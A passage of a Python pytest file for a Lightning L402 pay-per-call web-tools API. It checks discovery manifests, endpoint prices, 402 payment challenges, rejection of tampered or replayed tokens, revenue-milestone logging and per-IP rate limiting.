            "/v1/batch-markdown": 40,
            "/v1/report/share": 15,
            "/v1/structured-extract": 25,
            "/v1/diff": 20,
            "/v1/diff-monitor": 20,
            "/v1/llms-audit": 30,
            "/v1/attestation/diff": 20,
            "/v1/fact-verify": 25,
            "/v1/llms-generate": 40,
            "/v1/site-map-extract": 60,
            "/v1/price-watch": 30,
            "/v1/workflow": 20,
            "/v1/table-extract": 20,
        }
        assert index_data["free_tier"]["calls_per_window"] == 0
        assert index_data["prepaid_topup"]["amounts_sats"] == [5000, 500, 100]
        assert index_data["fair_billing"] is True
        assert index_data["discovery"]["llms_txt"] == f"{PUBLIC_BASE}/llms.txt"
        assert index.headers["x-content-type-options"] == "nosniff"
        assert index.headers["x-frame-options"] == "DENY"
        assert index.headers["referrer-policy"] == "no-referrer"

        health = client.get("/healthz")
        assert health.status_code == 200
        health_body = health.json()
        assert {"status", "service", "version", "demo_mode", "integrity"} <= set(health_body)
        assert health_body["status"] == "ok"
        assert health_body["service"] == settings.app_name
        assert health_body["version"] == settings.api_version
        assert health_body["demo_mode"] is True
        assert health_body["integrity"]["ok"] is True

        llms = client.get("/llms.txt")
        assert llms.status_code == 200
        assert llms.headers["content-type"].startswith("text/plain")
        text = llms.text
        assert text.startswith("# SatFetch — Dual-Rail Pay-Per-Call API")
        assert "USDC on Base (x402)" in text and "Bitcoin Lightning (L402)" in text
        for needle in (
            f"Base URL: {PUBLIC_BASE}",
            "POST /v1/clean-markdown - 10 sats",
            "POST /v1/extract-metadata - 5 sats",
            "POST /v1/render-extract - 35 sats",
            "POST /v1/web-search - 20 sats",
            "POST /v1/dns-ssl-audit - 15 sats",
            "WWW-Authenticate: L402 macaroon=\"...\", invoice=\"...\"",
            "Authorization: L402 <macaroon>:<preimage>",
            "HTTP 402",
            "DEMO_MODE=true",
            "mcp_server.py",
            "site-report",
            "Recommended AI-agent workflow",
            f"POST {PUBLIC_BASE}/v1/topup",
            "Fair billing",
        ):
            assert needle in text
        assert "http://localhost" not in text

        plugin = client.get("/.well-known/ai-plugin.json")
        assert plugin.status_code == 200
        plugin_data = plugin.json()
        assert plugin_data["schema_version"] == "v1"
        assert plugin_data["name_for_model"] == "l402_web_tools"
        assert plugin_data["api"] == {"type": "openapi", "url": f"{PUBLIC_BASE}/openapi.json"}
        assert "HTTP 402" in plugin_data["description_for_model"]
        assert plugin_data["x-l402"]["prices_sats"] == {
            "/v1/clean-markdown": 10,
            "/v1/extract-metadata": 5,
            "/v1/render-extract": 35,
            "/v1/web-search": 20,
            "/v1/dns-ssl-audit": 15,
            "/v1/pdf-to-markdown": 10,
            "/v1/site-report": 50,
            "/v1/screenshot-pdf": 50,
            "/v1/webhook-box": 20,
            "/v1/fix-lookup": 10,
            "/v1/agent-reputation": 10,
            "/v1/vault/put": 5,
            "/v1/pipeline": 75,
            "/v1/watch": 50,
            "/v1/batch-markdown": 40,
            "/v1/report/share": 15,
    "/v1/structured-extract": 25,
            "/v1/diff": 20,
            "/v1/diff-monitor": 20,
            "/v1/llms-audit": 30,
            "/v1/attestation/diff": 20,
            "/v1/fact-verify": 25,
            "/v1/llms-generate": 40,
            "/v1/site-map-extract": 60,
            "/v1/price-watch": 30,
            "/v1/workflow": 20,
            "/v1/table-extract": 20,
        }
        assert plugin_data["x-l402"]["demo_mode"] is True
        assert plugin_data["x-l402"]["prepaid"]["amounts_sats"] == [5000, 500, 100]
        assert plugin_data["x-l402"]["free_tier"]["header_remaining"] == "X-Free-Calls-Remaining"
        assert "render-extract" in plugin_data["description_for_model"]
        assert "web-search" in plugin_data["description_for_model"]

        manifest = client.get("/.well-known/mcp.json")
        assert manifest.status_code == 200
        manifest_data = manifest.json()
        assert manifest_data["name"] == "l402-web-tools"
        assert sorted(tool["name"] for tool in manifest_data["tools"]) == sorted([
            "render_extract",
            "dns_ssl_audit",
            "pdf_to_markdown",
            "site_report",
            "screenshot_pdf",
            "webhook_box",
            "clean_markdown",
            "extract_metadata",
            "web_search",
            "fix_lookup",
            "agent_reputation",
            "vault_put",
            "pipeline",
            "watch",
            "batch_markdown",
            "report_share",
            "structured_extract",
            "semantic_diff",
            "diff_monitor",
            "llms_audit",
            "attestation_diff",
            "fact_verify",
            "llms_generate",
            "site_map_extract",
            "price_watch",
            "workflow",
            "table_extract",
        ])
        tools_by_name = {tool["name"]: tool for tool in manifest_data["tools"]}
        assert {tool["name"]: tool["price_sats"] for tool in manifest_data["tools"]} == {
            "render_extract": 35,
            "dns_ssl_audit": 15,
            "pdf_to_markdown": 10,
            "site_report": 50,
            "screenshot_pdf": 50,
            "webhook_box": 20,
            "clean_markdown": 10,
            "extract_metadata": 5,
            "web_search": 20,
            "fix_lookup": 10,
            "agent_reputation": 10,
            "vault_put": 5,
            "pipeline": 75,
            "watch": 50,
            "batch_markdown": 40,
            "report_share": 15,
            "structured_extract": 25,
            "semantic_diff": 20,
            "diff_monitor": 20,
            "llms_audit": 30,
            "attestation_diff": 20,
            "fact_verify": 25,
            "llms_generate": 40,
            "site_map_extract": 60,
            "price_watch": 30,
            "workflow": 20,
            "table_extract": 20,
        }
        assert manifest_data["tools"][0]["endpoint"] == f"{PUBLIC_BASE}/v1/render-extract"
        assert tools_by_name["dns_ssl_audit"]["input_schema"]["required"] == ["domain"]
        assert tools_by_name["render_extract"]["endpoint"] == f"{PUBLIC_BASE}/v1/render-extract"
        assert tools_by_name["render_extract"]["input_schema"]["required"] == ["url"]
        assert tools_by_name["web_search"]["input_schema"]["required"] == ["query"]
        assert tools_by_name["web_search"]["price_sats"] == 20
        assert manifest_data["server"]["command"] == "uvx"
        assert manifest_data["server"]["args"] == ["satsforge-mcp"]
        assert manifest_data["server"]["env"]["L402_API_BASE_URL"] == PUBLIC_BASE
        assert manifest_data["mcpServers"]["l402-web-tools"]["env"]["L402_API_BASE_URL"] == PUBLIC_BASE
        assert manifest_data["payment"]["protocol"] == "L402"
        assert manifest_data["payment"]["authorization"]["format"] == "L402 <macaroon>:<preimage>"
        assert manifest_data["payment"]["single_use"] is True
        assert manifest_data["payment"]["demo_mode"] is True

        openapi_response = client.get("/openapi.json")
        assert openapi_response.status_code == 200
        schema = openapi_response.json()
        assert schema["servers"] == [{"url": PUBLIC_BASE, "description": "Public base URL"}]
        assert schema["components"]["securitySchemes"]["L402"]["name"] == "Authorization"
        for path, price in (("/v1/clean-markdown", 10), ("/v1/extract-metadata", 5), ("/v1/render-extract", 35), ("/v1/web-search", 20), ("/v1/dns-ssl-audit", 15)):
            operation = schema["paths"][path]["post"]
            assert operation["x-price-sats"] == price
            assert operation["security"] == [{"L402": []}]
            assert "402" in operation["responses"]
            assert "503" in operation["responses"]
            assert "requestBody" in operation
        for free_path in (
            "/llms.txt",
            "/.well-known/ai-plugin.json",
            "/.well-known/mcp.json",
            "/healthz",
            *PAYMENT_DISCOVERY_PATHS,
        ):
            assert free_path in schema["paths"]
        for path in ("/v1/clean-markdown", "/v1/extract-metadata", "/v1/render-extract", "/v1/web-search", "/v1/dns-ssl-audit"):
            schema_402 = schema["paths"][path]["post"]["responses"]["402"]["content"]["application/json"]["schema"]
            properties = schema_402["properties"]
            for field in (
                "error", "reason", "message", "endpoint", "method", "price_sats", "currency",
                "payment_hash", "invoice", "macaroon", "expires_at", "expires_in_seconds",
                "demo_mode", "discovery", "demo_preimage", "instructions",
            ):
                assert field in properties
                assert field in schema_402["required"] or field == "demo_preimage"
            assert "protocol" not in properties
        topup_operation = schema["paths"]["/v1/topup"]["post"]
        assert topup_operation["x-topup-amounts-sats"] == [5000, 500, 100]
        assert "402" in topup_operation["responses"]
        # The generated selectors schema must equal the catalog schema served to agents.
        render_request_schema = schema["components"]["schemas"]["RenderExtractRequest"]
        catalog_selectors = ENDPOINTS_BY_PATH["/v1/render-extract"].input_schema["properties"]["selectors"]
        assert render_request_schema["properties"]["selectors"] == catalog_selectors
        assert catalog_selectors["maxProperties"] == 5
        assert catalog_selectors["additionalProperties"]["oneOf"][1]["maxItems"] == 3
        topup_request_schema = schema["components"]["schemas"]["TopupRequest"]
        assert topup_request_schema["properties"]["amount_sats"]["enum"] == [5000, 500, 100]
        assert "100 and 500 sats quick start" in plugin_data["description_for_model"]
        assert "L402" in schema["info"]["description"]
        assert "DEMO_MODE=true" in schema["info"]["description"]
        assert "EUR 15.00" in schema["info"]["description"]


def test_discovery_production_mode_hides_demo_details(tmp_path: Path) -> None:
    settings = make_prod_settings(tmp_path)
    app = make_app(settings, lightning_backend=FakeLightningBackend(), fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        assert client.get("/healthz").json()["demo_mode"] is False
        llms = client.get("/llms.txt").text
        assert "DEMO_MODE=true" not in llms
        assert "demo_preimage" not in llms
        assert "Demo mode" not in llms
        assert client.get("/.well-known/ai-plugin.json").json()["x-l402"]["demo_mode"] is False
        mcp_manifest = client.get("/.well-known/mcp.json").json()
        assert mcp_manifest["payment"]["demo_mode"] is False
        assert "demo_preimage" not in mcp_manifest["payment"]["automatic_payment"]
        for path in PAYMENT_DISCOVERY_PATHS:
            payment_discovery = client.get(path).json()
            assert payment_discovery["demo_mode"] is False
            assert "demo_preimage" not in json.dumps(payment_discovery)
        schema = client.get("/openapi.json").json()
        assert "DEMO_MODE=true" not in schema["info"]["description"]


@pytest.mark.parametrize(
    ("path", "payload", "price"),
    [
        ("/v1/clean-markdown", {"url": "https://example.com/article"}, 10),
        ("/v1/extract-metadata", {"url": "https://example.com/article"}, 5),
        ("/v1/dns-ssl-audit", {"domain": "example.com"}, 15),
    ],
)
def test_paid_endpoints_return_402_with_clear_l402_challenge(tmp_path: Path, path: str, payload: dict[str, Any], price: int) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        response = client.post(path, json=payload)
        assert response.status_code == 402
        www = response.headers["www-authenticate"]
        assert www.startswith(f'L402 macaroon="')
        assert '", invoice="' in www
        assert www.endswith('"')
        data = response.json()
        assert data["error"] == "payment_required"
        assert data["reason"] == "missing_authorization"
        assert data["endpoint"] == path
        assert data["method"] == "POST"
        assert data["price_sats"] == price
        assert len(data["payment_hash"]) == 64
        assert data["invoice"].startswith("demo-invoice-")
        assert data["macaroon"] in www
        assert data["invoice"] in www
        assert data["demo_mode"] is True
        assert data["demo_preimage"] == TEST_PREIMAGE
        assert data["currency"] == "sat"
        assert data["expires_at"].endswith("Z")
        assert 0 < data["expires_in_seconds"] <= 300
        assert isinstance(data["instructions"], list) and len(data["instructions"]) == 3
        assert f"Authorization: L402 {data['macaroon']}:{TEST_PREIMAGE}" in " ".join(data["instructions"])
        assert data["discovery"] == _expected_discovery_links()
        combined = response.text + www
        assert TEST_SECRET not in combined
        macaroon = Macaroon.deserialize(data["macaroon"])
        assert macaroon.location == PUBLIC_BASE
        assert macaroon.identifier.startswith("l402:")
        caveats = {c.caveat_id.split("=", 1)[0]: c.caveat_id.split("=", 1)[1] for c in macaroon.caveats}
        assert set(caveats) == {"payment_id", "payment_hash", "amount_sats", "resource", "expires_at", "kid"}
        assert len(caveats["kid"]) == 8
        assert caveats["resource"] == path and caveats["amount_sats"] == str(price)
        assert caveats["payment_hash"] == data["payment_hash"]
        assert response.headers["x-ratelimit-limit"] == "1000"


def test_demo_paid_flow_clean_markdown_logs_revenue_and_blocks_replay(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        response = client.post(
            "/v1/clean-markdown",
            json={"url": "https://example.com/article"},
            headers=auth_headers(challenge),
        )
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["requested_url"] == "https://example.com/article"
        assert data["url"] == "https://example.com/article"
        assert data["title"] == "Paginatitel - Voorbeeldsite"
        assert "# Grote kop" in data["markdown"]
        assert "KOOP NU" not in data["markdown"]
        assert data["word_count"] == count_words(data["markdown"])
        assert data["markdown_characters"] == len(data["markdown"])
        assert response.headers["x-l402-paid-sats"] == "10"
        assert response.headers["cache-control"] == "no-store"
        assert response.headers["x-content-type-options"] == "nosniff"
        assert "x-revenue-milestone" not in response.headers
        assert len(fetcher.calls) == 1 and fetcher.calls[0] == {"url": "https://example.com/article", "require_html": True}

        rows = db_rows(tmp_path, "SELECT * FROM payments")
        assert len(rows) == 1
        record = rows[0]
        assert record["endpoint"] == "/v1/clean-markdown"
        assert record["amount_sats"] == 10
        assert record["provider"] == "demo"
        assert record["payment_hash"] == TEST_PAYMENT_HASH
        assert "preimage" not in json.dumps(record).lower()
        assert TEST_PREIMAGE not in db_dump(tmp_path)

        replay = client.post(
            "/v1/clean-markdown",
            json={"url": "https://example.com/article"},
            headers=auth_headers(challenge),
        )
        assert replay.status_code == 401
        assert _strip_agent_fields(replay.json()) == UNAUTHORIZED_BODY
        assert replay.headers["www-authenticate"].startswith("L402")
        assert len(db_rows(tmp_path, "SELECT * FROM payments")) == 1
        assert app.state.store.total_sats == 10
        assert app.state.store.payment_count == 1


def test_demo_paid_flow_extract_metadata(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher(html=METADATA_HTML)
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    url = "https://example.com/articles/1"
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/extract-metadata", {"url": url})
        response = client.post("/v1/extract-metadata", json={"url": url}, headers=auth_headers(challenge))
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["title"] == "Meta Titel"
        assert data["language"] == "nl-BE"
        assert data["canonical_url"] == "https://example.com/canonical-page"
        assert data["open_graph"]["og:image"] == ["https://cdn.example.com/a.jpg", "https://cdn.example.com/b.jpg"]
        assert len(data["json_ld"]) == 3
        assert [link["url"] for link in data["external_links"]] == [
            "https://other.org/path?x=1#frag",
            "https://cdn.other.net/lib.js",
            "https://other.org/path?x=1#frag",
        ]
        assert response.headers["x-l402-paid-sats"] == "5"
        assert app.state.store.total_sats == 5


def test_demo_paid_flow_dns_ssl_audit(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    auditor = FakeAuditor()
    app = make_app(settings, fetcher=FakeFetcher(), auditor=auditor)
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/dns-ssl-audit", {"domain": "Example.COM"})
        response = client.post("/v1/dns-ssl-audit", json={"domain": "Example.COM"}, headers=auth_headers(challenge))
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["domain"] == "example.com"
        assert data["score"] == 100
        assert data["dns"]["SPF"]["valid"] is True
        assert data["tls"]["issuer"] == "DigiCert Inc"
        assert response.headers["x-l402-paid-sats"] == "15"
        assert auditor.calls == ["Example.COM"]
        assert app.state.store.total_sats == 15


def test_invalid_mismatched_and_tampered_tokens_receive_402(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=1000)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        url_payload = {"url": "https://example.com/article"}

        for header, _reason in (
            ("Basic dXNlcjpwYXNz", "malformed_authorization"),
            ("L402 abcdef", "malformed_authorization"),
            (f"L402 {challenge['macaroon']}:{'0' * 64}", "invalid_preimage"),
            (f"L402 {challenge['macaroon'][:-6]}AAAAAA:{TEST_PREIMAGE}", "invalid_macaroon"),
        ):
            response = client.post("/v1/clean-markdown", json=url_payload, headers={"Authorization": header})
            assert response.status_code == 401, (header, response.text)
            assert _strip_agent_fields(response.json()) == UNAUTHORIZED_BODY

        wrong_resource = client.post("/v1/extract-metadata", json=url_payload, headers=auth_headers(challenge))
        assert wrong_resource.status_code == 401
        assert _strip_agent_fields(wrong_resource.json()) == UNAUTHORIZED_BODY

        payment_id = uuid.uuid4().hex
        wrong_price_macaroon = Macaroon(location=PUBLIC_BASE, identifier=f"l402:{payment_id}", key=TEST_SECRET)
        for key, value in {
            "payment_id": payment_id,
            "payment_hash": TEST_PAYMENT_HASH,
            "amount_sats": "1",
            "resource": "/v1/extract-metadata",
            "expires_at": str(int(time.time()) + 600),
        }.items():
            wrong_price_macaroon.add_first_party_caveat(f"{key}={value}")
        wrong_price = client.post(
            "/v1/extract-metadata",
            json=url_payload,
            headers={"Authorization": f"L402 {wrong_price_macaroon.serialize()}:{TEST_PREIMAGE}"},
        )
        assert wrong_price.status_code == 401
        assert _strip_agent_fields(wrong_price.json()) == UNAUTHORIZED_BODY

        # None of the rejected tokens consumed the valid challenge or produced revenue.
        assert app.state.store.total_sats == 0
        valid = client.post("/v1/clean-markdown", json=url_payload, headers=auth_headers(challenge))
        assert valid.status_code == 200
        assert app.state.store.total_sats == 10


async def test_l402_service_expiry_macaroons_and_invalid_backend_invoice(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, invoice_expiry_seconds=300)
    clock = [1_700_000_000.0]
    service = L402Service(settings, DemoBackend(TEST_PREIMAGE), now_fn=lambda: clock[0])
    spec = ENDPOINTS_BY_PATH["/v1/clean-markdown"]

    challenge = await service.create_challenge(spec)
    assert challenge.expires_at == 1_700_086_700
    assert challenge.expires_in_seconds == 86700
    assert challenge.invoice_expires_at == 1_700_000_300
    assert challenge.invoice_expires_in_seconds == 300
    assert challenge.payment_hash == TEST_PAYMENT_HASH
    assert challenge.price_sats == 10 and challenge.resource == "/v1/clean-markdown"
    macaroon = Macaroon.deserialize(challenge.macaroon)
    caveat_keys = {caveat.caveat_id.split("=", 1)[0] for caveat in macaroon.caveats}
    assert caveat_keys == {"payment_id", "payment_hash", "amount_sats", "resource", "expires_at", "kid"}
    assert macaroon.identifier == "l402:" + dict(c.caveat_id.split("=", 1) for c in macaroon.caveats)["payment_id"]

    parsed = service.parse_authorization(f"L402 {challenge.macaroon}:{TEST_PREIMAGE}")
    assert parsed.valid is True and parsed.kind == "single"
    assert parsed.resource == spec.path and parsed.amount_sats == 10
    assert parsed.preimage == TEST_PREIMAGE
    check = await service.check_settlement(parsed)
    assert check.ok is True

    wrong_preimage = service.parse_authorization(f"L402 {challenge.macaroon}:{'0' * 64}")
    assert wrong_preimage.valid is False and wrong_preimage.reason == "invalid_preimage"

    clock[0] += 301
    still_valid = service.parse_authorization(f"L402 {challenge.macaroon}:{TEST_PREIMAGE}")
    assert still_valid.valid is True
    clock[0] += 86400
    expired = service.parse_authorization(f"L402 {challenge.macaroon}:{TEST_PREIMAGE}")
    assert expired.valid is False and expired.reason == "token_expired"
    clock[0] = 1_700_000_301

    topup = await service.create_topup_challenge(100)
    assert topup.kind == "prepaid" and topup.price_sats == 100 and topup.resource == "/v1/topup"
    assert topup.invoice_expires_at == 1_700_000_301 + 300
    assert topup.expires_at == 1_700_000_301 + settings.prepaid_macaroon_expiry_seconds
    topup_macaroon = Macaroon.deserialize(topup.macaroon)
    assert {c.caveat_id.split("=", 1)[0] for c in topup_macaroon.caveats} == {
        "kind", "payment_id", "payment_hash", "amount_sats", "resource", "expires_at", "invoice_expires_at", "kid"
    }
    topup_parsed = service.parse_authorization(f"L402 {topup.macaroon}:{TEST_PREIMAGE}")
    assert topup_parsed.valid is True and topup_parsed.kind == "prepaid"
    assert topup_parsed.resource == "prepaid" and topup_parsed.amount_sats == 100
    with pytest.raises(ValueError):
        await service.create_topup_challenge(7)

    fresh = await service.create_challenge(spec)
    assert service.parse_authorization(f"L402 {fresh.macaroon}:{TEST_PREIMAGE}").valid is True

    class BadInvoiceBackend:
        provider_name = "bad"

        async def create_invoice(self, *, amount_sats: int, memo: str, expiry_seconds: int) -> Invoice:
            return Invoice(payment_hash="not-hex", invoice="lnbc1")

        async def get_payment_status(self, payment_hash: str) -> PaymentStatus:
            return PaymentStatus(paid=True, preimage=TEST_PREIMAGE)

        async def close(self) -> None:
            return None

    bad_service = L402Service(settings, BadInvoiceBackend())
    with pytest.raises(LightningError):
        await bad_service.create_challenge(spec)


def test_real_provider_flow_failure_modes_and_lifecycle(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    settings = make_prod_settings(tmp_path)
    backend = FakeLightningBackend()
    fetcher = FakeFetcher()
    auditor = FakeAuditor()
    app = make_app(settings, lightning_backend=backend, fetcher=fetcher, auditor=auditor)
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        first = client.post("/v1/clean-markdown", json=payload)
        assert first.status_code == 402
        data = first.json()
        assert data["demo_mode"] is False
        assert "demo_preimage" not in data
        assert "Pay the BOLT-11 invoice" in " ".join(data["instructions"])
        assert backend.invoices[-1]["amount_sats"] == 10
        assert backend.invoices[-1]["expiry_seconds"] == 300
        assert "Clean Markdown" in backend.invoices[-1]["memo"] and "10 sats" in backend.invoices[-1]["memo"]

        paid = client.post(
            "/v1/clean-markdown",
            json=payload,
            headers={"Authorization": f"L402 {data['macaroon']}:{TEST_PREIMAGE}"},
        )
        assert paid.status_code == 200, paid.text
        assert paid.headers["x-l402-paid-sats"] == "10"
        # Primary L402 verification is local: SHA256(preimage) matches payment_hash.
        assert backend.status_calls == 0
        assert app.state.store.total_sats == 10
        rows = db_rows(tmp_path, "SELECT * FROM payments")
        assert len(rows) == 1 and rows[0]["provider"] == "fake"

        # A matching local preimage is accepted even when the wallet status endpoint answers unpaid.
        backend.paid = False
        local_challenge = request_challenge(client, "/v1/clean-markdown", payload)
        local_ok = client.post("/v1/clean-markdown", json=payload, headers={"Authorization": f"L402 {local_challenge['macaroon']}:{TEST_PREIMAGE}"})
        assert local_ok.status_code == 200, local_ok.text
        assert backend.status_calls == 0
        assert app.state.store.total_sats == 20
        backend.paid = True

        # A wrong preimage is a uniform 401 and never reaches the wallet backend.
        mismatch_challenge = request_challenge(client, "/v1/clean-markdown", payload)
        mismatch = client.post("/v1/clean-markdown", json=payload, headers={"Authorization": f"L402 {mismatch_challenge['macaroon']}:{OTHER_PREIMAGE}"})
        assert mismatch.status_code == 401
        assert _strip_agent_fields(mismatch.json()) == UNAUTHORIZED_BODY
        assert backend.status_calls == 0
        assert app.state.store.total_sats == 20

        # Invoice creation failure -> 503. Use a fresh endpoint so an open challenge
        # from the previous attempts cannot be reused.
        backend.fail_create = True
        unavailable = client.post("/v1/extract-metadata", json=payload)
        assert unavailable.status_code == 503
        assert unavailable.json()["error"] == "lightning_unavailable"
        assert unavailable.headers["retry-after"] == "5"
        backend.fail_create = False

        # Top-up activation still uses the secondary wallet settlement poller: a lookup
        # failure returns 503 and never credits the balance.
        topup_challenge = client.post("/v1/topup", json={"amount_sats": 100}).json()
        backend.fail_status = True
        failed_topup = client.post(
            "/v1/topup",
            json={"amount_sats": 100},
            headers={"Authorization": f"L402 {topup_challenge['macaroon']}:{TEST_PREIMAGE}"},
        )
        assert failed_topup.status_code == 503
        assert failed_topup.json()["error"] == "lightning_unavailable"
        assert app.state.store.total_sats == 20
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup_challenge)) is None
        backend.fail_status = False

    assert backend.closed is True
    assert fetcher.closed is True
    assert auditor.closed is True


def test_state_store_eur_goal_boundary_logging_persistence_and_report(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    db = tmp_path / "nested" / "api_state.db"
    # At 1,000,000 EUR/BTC: 20 sats = EUR 0.20 exactly (not exceeded), 21 sats crosses.
    store = StateStore(db, 0.20, fallback_btc_eur_rate=1_000_000.0)

    def pay(payment_id: str, amount: int, endpoint: str = "/v1/clean-markdown") -> Any:
        state = store.reserve_token(
            payment_id=payment_id,
            payment_hash=TEST_PAYMENT_HASH,
            endpoint=endpoint,
            amount_sats=amount,
            provider="demo",
        )
        assert state == "reserved"
        return store.settle_token(payment_id, btc_eur_rate=1_000_000.0)

    with caplog.at_level(logging.WARNING, logger="app.revenue"):
        first = pay("pay-1", 5)
        assert first.total_sats == 5 and first.total_eur == pytest.approx(0.05)
        assert first.milestone_reached_now is False
        assert store.reserve_token(
            payment_id="pay-1", payment_hash=TEST_PAYMENT_HASH, endpoint="/v1/clean-markdown", amount_sats=5, provider="demo"
        ) == "already_used"
        assert store.settle_token("pay-1", btc_eur_rate=1_000_000.0) is None
        second = pay("pay-2", 15)
        assert second.total_sats == 20 and second.milestone_reached_now is False
        assert "REVENUE MILESTONE REACHED" not in caplog.text

        crossing = pay("pay-3", 1, "/v1/extract-metadata")
        assert crossing.total_sats == 21 and crossing.total_eur == pytest.approx(0.21)
        assert crossing.milestone_reached_now is True
        assert "REVENUE MILESTONE REACHED" in caplog.text
        assert "21 sats" in caplog.text and "EUR 0.2100" in caplog.text and "EUR 0.20 goal" in caplog.text

        after = pay("pay-4", 10)
        assert after.total_sats == 31 and after.milestone_reached_now is False

    assert len([msg for msg in caplog.messages if "REVENUE MILESTONE REACHED" in msg]) == 1

    conn = sqlite3.connect(str(db))
    try:
        assert conn.execute("PRAGMA journal_mode").fetchone()[0].lower() == "wal"
        assert conn.execute("SELECT COUNT(*) FROM payments").fetchone()[0] == 4
        assert conn.execute("SELECT SUM(amount_sats) FROM payments").fetchone()[0] == 31
    finally:
        conn.close()

    # Persistence across instances: totals, consumed tokens and the milestone flag survive.
    reloaded = StateStore(db, 0.20, fallback_btc_eur_rate=1_000_000.0)
    assert reloaded.total_sats == 31 and reloaded.payment_count == 4
    assert reloaded.is_consumed("pay-3")
    assert reloaded.reserve_token(
        payment_id="pay-3", payment_hash=TEST_PAYMENT_HASH, endpoint="/v1/clean-markdown", amount_sats=1, provider="demo"
    ) == "already_used"
    assert reloaded.total_sats == 31
    assert len([msg for msg in caplog.messages if "REVENUE MILESTONE REACHED" in msg]) == 1

    report = reloaded.report(btc_eur_rate=1_000_000.0, rate_source="fallback")
    assert report["payments"] == 4 and report["total_sats"] == 31
    assert report["total_eur"] == pytest.approx(0.31)
    assert report["goal_eur"] == 0.20 and report["goal_exceeded"] is True
    assert report["eur_remaining_to_goal"] == 0.0
    assert report["goal_sats_equivalent"] == pytest.approx(20.0)
    assert report["per_endpoint"]["/v1/clean-markdown"] == {"payments": 3, "sats": 30, "eur": 0.3}
    assert report["per_endpoint"]["/v1/extract-metadata"] == {"payments": 1, "sats": 1, "eur": 0.01}
    cli_report = build_revenue_report(db, 0.20, btc_eur_rate=1_000_000.0)
    assert cli_report["total_sats"] == 31 and cli_report["goal_exceeded"] is True
    assert TEST_PREIMAGE not in db_dump(tmp_path)


def test_api_eur_milestone_is_logged_and_returned_as_header(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    # 1,000,000 EUR/BTC and EUR 0.20 goal: 30 sats = EUR 0.30 crosses the goal.
    settings = make_settings(
        tmp_path,
        revenue_goal_eur=0.20,
        fallback_btc_eur_rate=1_000_000.0,
        rate_limit_requests=1000,
    )
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    article = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        with caplog.at_level(logging.WARNING, logger="app.revenue"):
            first = client.post("/v1/clean-markdown", json=article, headers=auth_headers(request_challenge(client, "/v1/clean-markdown", article)))
            assert first.status_code == 200
            assert "x-revenue-milestone" not in first.headers
            second = client.post("/v1/extract-metadata", json=article, headers=auth_headers(request_challenge(client, "/v1/extract-metadata", article)))
            assert second.status_code == 200
            assert "x-revenue-milestone" not in second.headers
            assert "REVENUE MILESTONE REACHED" not in caplog.text

            third = client.post("/v1/dns-ssl-audit", json={"domain": "example.com"}, headers=auth_headers(request_challenge(client, "/v1/dns-ssl-audit", {"domain": "example.com"})))
            assert third.status_code == 200
            assert third.headers["x-revenue-milestone"] == "level-1-0.20-eur"
            assert "REVENUE MILESTONE REACHED" in caplog.text
            assert "30 sats" in caplog.text and "EUR 0.3000" in caplog.text
            assert "EUR 0.20 goal" in caplog.text
            assert TEST_PREIMAGE not in caplog.text

            fourth = client.post("/v1/extract-metadata", json=article, headers=auth_headers(request_challenge(client, "/v1/extract-metadata", article)))
            assert fourth.status_code == 200
            assert "x-revenue-milestone" not in fourth.headers
            assert len([msg for msg in caplog.messages if "REVENUE MILESTONE REACHED" in msg]) == 1
        assert app.state.store.total_sats == 35
        assert app.state.store.payment_count == 4


def test_rate_limit_per_ip_respects_trusted_proxy_headers(tmp_path: Path) -> None:
    settings = make_settings(
        tmp_path,
        rate_limit_requests=2,
        rate_limit_window_seconds=60,
        trust_proxy_headers=True,
        trusted_proxy_header="CF-Connecting-IP",
    )
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app, client=("127.0.0.1", 50000)) as client:
        ip_a = {"CF-Connecting-IP": "203.0.113.10"}
        first = client.get("/v1/topup", headers=ip_a)
        second = client.get("/v1/topup", headers=ip_a)
        assert first.status_code == 200 and second.status_code == 200
        assert first.headers["x-ratelimit-limit"] == "2"
        assert first.headers["x-ratelimit-remaining"] == "1"
        assert second.headers["x-ratelimit-remaining"] == "0"
        assert int(second.headers["x-ratelimit-reset"]) >= 1

        third = client.get("/v1/topup", headers=ip_a)
        assert third.status_code == 429
        assert third.json()["error"] == "rate_limit_exceeded"
        assert int(third.headers["retry-after"]) >= 1
        assert third.headers["x-ratelimit-remaining"] == "0"
        assert third.headers["x-content-type-options"] == "nosniff"

        other_ip = client.get("/v1/topup", headers={"CF-Connecting-IP": "203.0.113.11"})
        assert other_ip.status_code == 200

        # 402 challenges also count toward the rate limit for an IP.
        ip_c = {"CF-Connecting-IP": "203.0.113.12"}
        for _ in range(2):
            assert client.post("/v1/clean-markdown", json={"url": "https://example.com/a"}, headers=ip_c).status_code == 402
        limited = client.post("/v1/clean-markdown", json={"url": "https://example.com/a"}, headers=ip_c)
        assert limited.status_code == 429

        # An invalid proxy header falls back to the next trusted header or the socket peer.
